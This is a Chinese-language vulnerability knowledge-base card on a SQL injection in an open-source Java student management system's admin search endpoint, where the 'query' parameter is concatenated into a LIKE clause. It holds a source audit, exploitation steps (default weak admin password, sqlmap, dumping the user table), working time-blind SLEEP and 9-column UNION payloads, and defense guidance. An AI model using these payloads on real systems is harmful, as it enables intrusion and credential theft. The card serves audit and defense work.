---
id: web-generic-sqli-student-manage-adminstudenturl-query-like-concat
title: 学生管理系统后台学生查询 query 参数 JDBC LIKE 拼接注入：sqlmap 时间盲注与 9 列 UNION 验证
type: scenario
domain: web
path: web/generic/sqli
technique: jdbc-statement-like-concat-search-query-injection
tags:
- web
- sqli
- java
- jdbc
- like-concat
- sqlmap
- time-blind
- union
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1065
  verified_at: '2026-12-11T12:50:51+08:00'
  notes: 已对照原文35张图核对：adminStudentUrl的query参数进入StudentDao LIKE拼接、ParamsUtils.wrapper非参数化、sqlmap时间盲注与9列UNION输出均与原文一致；接口位于/admin/*受角色过滤器保护
url: /docs/web/generic/sqli/web-generic-sqli-student-manage-adminstudenturl-query-like-concat/
draft: false
kb_aliases:
- adminStudentUrl SQL 注入
- 学生管理系统 SQL 注入
- JDBC LIKE 拼接注入
- 后台搜索框 SQL 注入
- append 拼接审计
---

## 一句话结论

传统 JavaWeb 学生管理系统的后台学生列表接口 `GET /admin/adminStudentUrl?query=` 把 `query` 直接拼进 `tb_student` 查询的 LIKE 子句（JDBC 字符串拼接，`ParamsUtils.wrapper` 包装不构成参数化），sqlmap 以单引号闭合后确认 MySQL 时间盲注与 9 列 UNION 注入；该接口挂在管理端 `AuthenticationFilter` 之后，需管理员会话，但注入点本身无二次过滤。

## 原理

- 入口 Servlet：`@WebServlet("/admin/adminStudentUrl")` 的 `doGet` 直接 `String query = request.getParameter("query")`，交给 `StudentService.getStudentList(query)`。
- DAO 层（`StudentDao.getStudentList`）：`select * from tb_student` 后按条件拼接：

  ```java
  if (query != null && !"".equals(query.trim())) {
      query = ParamsUtils.wrapper(query);   // 只是字符串包装，不是预编译参数
      sql += " where student_no like '" + query + "' or student_name like '" + query + "' ...";
  }
  sql += " order by create_time desc";
  ```

- 三个 LIKE 条件都使用同一个 `query` 变量做字符串拼接，没有任何 `PreparedStatement` 参数绑定；`ParamsUtils.wrapper` 只做格式包装，无法阻止引号闭合。输入 `1'` 即跳出 LIKE 字符串，后续 `AND (...)`、`UNION SELECT` 均为合法 SQL。
- sqlmap 识别出两类可注入：MySQL >= 5.0.12 时间盲注（`AND (SELECT 9437 FROM (SELECT(SLEEP(5)))HjqJ) AND 'Nzfk'='Nzfk`）与 9 列 UNION 查询（`query=1' UNION ALL SELECT CONCAT(...),NULL,NULL,NULL,...-- -`），说明 SELECT 列数为 9、回显可用 UNION 直接拿数据。
- 同类拼接在课程、成绩等 DAO（`CourseDao`、`ScoreDao` 中 `course_no like '"+query+"'` 等）同样存在，审计时全局搜索字符串 `append`/`+` 可批量定位；本文只对上述一处做了 sqlmap 实测。
- 鉴权边界：`/admin/*` 由另一个 `AuthenticationFilter` 校验 `session.loginUser.userType == 1`，分号路径参数手法绕不过该角色校验，故注入需先取得管理员账号；但入口本身对 `query` 无类型、引号、关键字过滤。

## 触发条件

- 目标为使用该学生管理系统（Gitee `huang-yk/student-manage`）或同型 JDBC 拼接后台搜索的项目。
- 攻击者持有管理员会话（该 `/admin/*` 接口受 `userType==1` 过滤器保护）。
- 查询参数进入 SQL 的 LIKE 子句且为字符串拼接，未走预编译参数绑定。
- 数据库为 MySQL（原文实测 MySQL >= 5.0.12），错误/时间差异可观测或 UNION 列数可枚举。

## 利用步骤

1. 登录后台（如 admin/123 之类的默认弱口令），抓取学生列表搜索请求：`GET /admin/adminStudentUrl?query=1`。
2. 手工验证：`query=1'` 观察报错/页面差异；`query=1' AND '1'='1` 与 `query=1' AND '1'='2` 对比布尔差异。
3. 用 sqlmap 接管请求：`sqlmap -u "...?query=1" --batch --level=3`（带管理员 Cookie），确认注入类型、后端 DBMS 与 UNION 列数（本例 9 列）。
4. 按需 dump `tb_user`（含用户名、MD5 密码）等表，或 UNION 回显其他表数据。
5. 检查同 DAO 的其他拼接点（课程名/学号搜索、删除、排序参数）是否同样可注入，扩大战果。

## PoC

```http
GET /StudentManage/admin/adminStudentUrl?query=1 HTTP/1.1
Host: target:8080
Cookie: JSESSIONID=<管理员会话>
```

```bash
# 原文实测（sqlmap 自动识别 URI 注入点）
sqlmap -u "http://192.168.21.1:8080/StudentManage/admin/adminStudentUrl?query=1" --batch
```

```text
Parameter: #1* (URI)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: ...?query=1' AND (SELECT 9437 FROM (SELECT(SLEEP(5)))HjqJ) AND 'Nzfk'='Nzfk'

    Type: UNION query
    Title: Generic UNION query (NULL) - 9 columns
    Payload: ...?query=1' UNION ALL SELECT CONCAT(0x7162767671,...),NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- -
```

## 变体与关联

- 参数复用：三个 LIKE 条件共用同一 `query`，一次闭合可在任意位置注入；也可尝试 `query=1%'`、`--+`、`#` 等注释变体。
- 同项目其他 DAO（CourseDao 课程号/课程名 like、ScoreDao 成绩查询）存在相同拼接模式，属同类审计点（原文未逐一实测）。
- 关联：[[web-generic-sqli-cynthia-user-list-like-time-blind]]（JDBC Statement + LIKE 拼接时间盲注的同型卡）；[[web-generic-sqli-excel-export-name-like-concat]]（后台导出接口 LIKE 拼接）；[[web-generic-sqli-jfinalcms-admin-findpage-like-filter-concat]]（后台分页搜索 LIKE 拼接）；[[code-analysis-source-audit-feature-code-reuse-sibling-sink-mining]]（同构 DAO 兄弟 sink 挖掘的审计方法）。
- 边界：若 DAO 改为 `PreparedStatement` 参数绑定或对 `query` 做白名单/转义（`%`、`_`、引号），注入失效；未登录时被 `/admin/*` 角色过滤器拦截。

## 检测与防御

- 代码层：所有用户输入进 SQL 一律用 `PreparedStatement` 参数绑定；LIKE 场景使用 `like ?` 并在参数中转义 `%`、`_`、`\`。
- 审计特征：全局搜索 `sql +=`、`+ query +`、`append(` 等字符串拼接；关注 `like '" + param + "'` 模式及仅做 `wrapper`/`trim` 包装的伪防护。
- 运行层：WAF 拦截 `query` 中的单引号、`UNION`、`SLEEP` 等关键字组合；数据库账号最小权限，避免 UNION 读取敏感表。
- 检测：管理员会话对同一接口的高频请求、`query` 参数出现 SQL 关键字/注释符、数据库日志中的 SLEEP/UNION 语句。
